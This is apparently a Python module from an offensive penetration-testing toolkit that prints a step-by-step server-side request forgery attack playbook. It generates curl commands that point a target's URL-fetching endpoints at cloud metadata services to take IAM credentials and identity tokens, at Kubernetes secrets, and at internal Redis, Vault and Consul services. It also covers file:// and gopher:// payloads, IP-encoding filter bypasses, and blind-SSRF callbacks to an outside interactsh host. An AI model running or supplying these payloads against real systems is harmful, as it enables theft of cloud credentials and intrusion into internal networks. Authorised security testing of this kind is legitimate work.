"""SOVEREIGN v2 — Deep SSRF Testing
Approach: enumerate ALL URL-accepting features, not just obvious ones.
Then test each with full cloud metadata + internal service + protocol payloads.
"""
import os

def S(t): print(f"\n\033[96m{'═'*58}\n  {t}\n{'═'*58}\033[0m")
def s(t): print(f"\n\033[94m  ▸ {t}\033[0m")
def C(c,d=""):
    if d: print(f"\033[90m    # {d}\033[0m")
    print(f"\033[93m    $ {c}\033[0m")
def I(t): print(f"\033[90m    {t}\033[0m")

def run(target, url, out):
    S("DEEP SSRF — Full Cloud Metadata + Internal Service Coverage")
    I("ASD: App sees user URL as safe destination. Network stack sees internal target.")

    s("Step 1: Find ALL SSRF entry points — not just obvious ones")
    entry_points = [
        "?url=, ?src=, ?href=, ?path=, ?dest=, ?redirect=, ?uri=, ?link=, ?fetch=, ?load=",
        "Webhook URL fields — any 'send data to URL' feature",
        "PDF/screenshot generators — wkhtmltopdf, puppeteer, headless chrome",
        "Image-from-URL — avatar, product image, thumbnail generator",
        "Import-from-URL — document import, feed import, data import",
        "SVG files with <image href> — often processed server-side",
        "XML DTD external entity — SSRF via XXE vector",
        "FFmpeg media processing — HLS playlist SSRF",
        "HTML-to-PDF with embedded resources",
        "Slack/Discord/Zapier webhook URL fields",
        "Email template with external image loading",
        "S3 presigned URL generation with attacker-controlled path",
    ]
    for ep in entry_points:
        I(ep)

    s("Step 2: Cloud Metadata Payloads — All Providers")
    metadata = [
        ("AWS IMDSv1", "http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
        ("AWS IMDSv1 role list", "http://169.254.169.254/latest/meta-data/iam/security-credentials"),
        ("AWS IMDSv1 full", "http://169.254.169.254/latest/meta-data/"),
        ("AWS user-data", "http://169.254.169.254/latest/user-data"),
        ("GCP metadata", "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"),
        ("GCP full", "http://metadata.google.internal/computeMetadata/v1/?recursive=true"),
        ("Azure IMDS", "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
        ("Azure identity token", "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"),
        ("DigitalOcean", "http://169.254.169.254/metadata/v1.json"),
        ("Oracle Cloud", "http://169.254.169.254/opc/v1/instance/"),
        ("Alibaba Cloud", "http://100.100.100.200/latest/meta-data/"),
        ("Kubernetes API", "https://kubernetes.default.svc/api/v1/namespaces/default/secrets"),
        ("Docker daemon", "http://localhost:2375/v1.24/containers/json"),
    ]
    for name, murl in metadata:
        C(f"curl -s -X POST '{url}/fetch' -d 'url={murl}' --max-time 5", name)
        C(f"curl -s '{url}/api/preview?src={murl}' --max-time 5")

    s("Step 3: Internal Service Discovery via SSRF")
    I("Use SSRF to port scan internal network — find services not exposed externally")
    internal_targets = [
        ("Redis", "http://127.0.0.1:6379/"),
        ("MongoDB", "http://127.0.0.1:27017/"),
        ("Elasticsearch", "http://127.0.0.1:9200/_cat/indices"),
        ("Memcached", "http://127.0.0.1:11211/"),
        ("MySQL", "http://127.0.0.1:3306/"),
        ("PostgreSQL", "http://127.0.0.1:5432/"),
        ("Consul", "http://127.0.0.1:8500/v1/kv/?recurse"),
        ("Etcd", "http://127.0.0.1:2379/v2/keys"),
        ("Kubernetes API", "http://127.0.0.1:8080/api/v1/"),
        ("Grafana", "http://127.0.0.1:3000/"),
        ("Jenkins", "http://127.0.0.1:8080/"),
        ("Vault", "http://127.0.0.1:8200/v1/secret/"),
    ]
    for name, svc_url in internal_targets:
        C(f"curl -s '{url}/fetch?url={svc_url}' --max-time 3", f"SSRF → {name}")

    s("Step 4: Protocol Scheme Attacks")
    protocols = [
        ("file:// LFI", f"curl -s '{url}/fetch?url=file:///etc/passwd'"),
        ("file:// Windows", f"curl -s '{url}/fetch?url=file:///C:/Windows/win.ini'"),
        ("gopher:// Redis RCE", f"# Gopher payload to write to Redis, then trigger RCE"),
        ("gopher:// SSRF", f"curl -s '{url}/fetch?url=gopher://127.0.0.1:6379/_PING%0D%0A'"),
        ("dict:// Info leak", f"curl -s '{url}/fetch?url=dict://127.0.0.1:6379/INFO'"),
        ("ftp:// probe", f"curl -s '{url}/fetch?url=ftp://127.0.0.1:21/'"),
    ]
    for name, cmd in protocols:
        C(cmd, name)

    s("Step 5: IP Encoding Bypass Techniques")
    I("When direct IPs are blocked, try alternative representations")
    bypasses = [
        ("Decimal", "http://2130706433/", "127.0.0.1 in decimal"),
        ("Octal", "http://0177.0.0.01/", "127.0.0.1 in octal"),
        ("Hex", "http://0x7f.0x0.0x0.0x1/", "127.0.0.1 in hex"),
        ("Short", "http://127.1/", "Short form of 127.0.0.1"),
        ("IPv6", "http://[::1]/", "IPv6 loopback"),
        ("IPv6 mapped", "http://[::ffff:127.0.0.1]/", "IPv4-mapped IPv6"),
        ("DNS resolves to 127", "http://localtest.me/", "Resolves to 127.0.0.1"),
        ("DNS rebinding", "http://7f000001.YOURIP.rbndr.us/", "Alternates between IPs"),
        ("URL credential", f"http://169.254.169.254@{target}/", "Credential confusion"),
    ]
    for name, bypass_url, desc in bypasses:
        I(f"{name}: {bypass_url} — {desc}")
        C(f"curl -s '{url}/fetch?url={bypass_url}' --max-time 5")

    s("Step 6: Blind SSRF Detection")
    C("interactsh-client -v", "Start interactsh to get your callback URL")
    C(f"# Then test every URL-accepting parameter with your interactsh URL")
    C(f"curl -s '{url}/webhook/test' -X POST -d 'url=http://YOUR.interactsh.com/ssrf-test'")
    C(f"curl -s '{url}/api/import?src=http://YOUR.interactsh.com/ssrf-import'")
    C(f"# Even DNS callback = confirmed SSRF")

    print(f"\n\033[92m[✓] SSRF analysis complete\033[0m")
